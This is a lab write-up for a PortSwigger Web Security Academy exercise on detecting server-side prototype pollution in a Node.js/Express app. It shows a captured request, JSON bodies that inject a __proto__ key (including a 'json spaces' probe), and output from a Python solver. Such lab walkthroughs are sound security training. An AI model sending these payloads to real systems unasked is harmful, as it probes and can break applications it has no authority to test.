# Lab: Detecting server-side prototype pollution without polluted property reflection

### Instructions

This lab is built on Node.js and the Express framework. It is vulnerable to server-side prototype pollution because it unsafely merges user-controllable input into a server-side JavaScript object.

To solve the lab, confirm the vulnerability by polluting Object.prototype in a way that triggers a noticeable but non-destructive change in the server's behavior. As this lab is designed to help you practice non-destructive detection techniques, you don't need to progress to exploitation.

You can log in to your own account with the following credentials: `wiener:peter`

Note:

When testing for server-side prototype pollution, it's possible to break application functionality or even bring down the server completely. If this happens to your lab, you can manually restart the server using the button provided in the lab banner. Remember that you're unlikely to have this option when testing real websites, so you should always use caution.


### Solution

Logging in an capturing a Change Address request in Burp we find:

```
POST /my-account/change-address HTTP/1.1
Host: 0a53000003775c19813df71600c8004b.web-security-academy.net
Cookie: session=Q168E9DNxSgxDoI7ofzOXOScSw12FQFH
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/json;charset=UTF-8
Content-Length: 168
Origin: https://0a53000003775c19813df71600c8004b.web-security-academy.net
Referer: https://0a53000003775c19813df71600c8004b.web-security-academy.net/my-account?id=wiener
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers
Connection: keep-alive

{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"Q168E9DNxSgxDoI7ofzOXOScSw12FQFH"}
```

Testing for prototype pollution we can update this to:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"Q168E9DNxSgxDoI7ofzOXOScSw12FQFH",
"__proto__": {
    "foo":"bar"
}}
```

But the new property is not reflected here in the response:

```json
{"username":"wiener","firstname":"Peter","lastname":"Wiener","address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","isAdmin":false}
```

This doesn't necessarily mean the application is not vulnerable though.

Because the goal of the lab is just to discover if the application is vulnerable and not to exploit it, we can update our payload to:

```json
{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":"Q168E9DNxSgxDoI7ofzOXOScSw12FQFH",
"__proto__": {
    "json spaces":10
}}
```

While the changes are not reflected in the response, the app is marked solved.

### Python Solution

See `proto_07.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Prototype_Pollution/Proto_07_detecting_server-side_prototype_pollution_without_polluted_property_reflection]
└─$ python proto_07.py https://0ab9001b0473d8d8821bddcc006a0048.web-security-academy.net/
[+] Logged in as wiener
[+] Status code: 200
[+] SessionID is: vrUApiJToxfzASCWlVNnkitvWw9S0raI
[*] Performing prototype pollution
[+] Lab solved!
```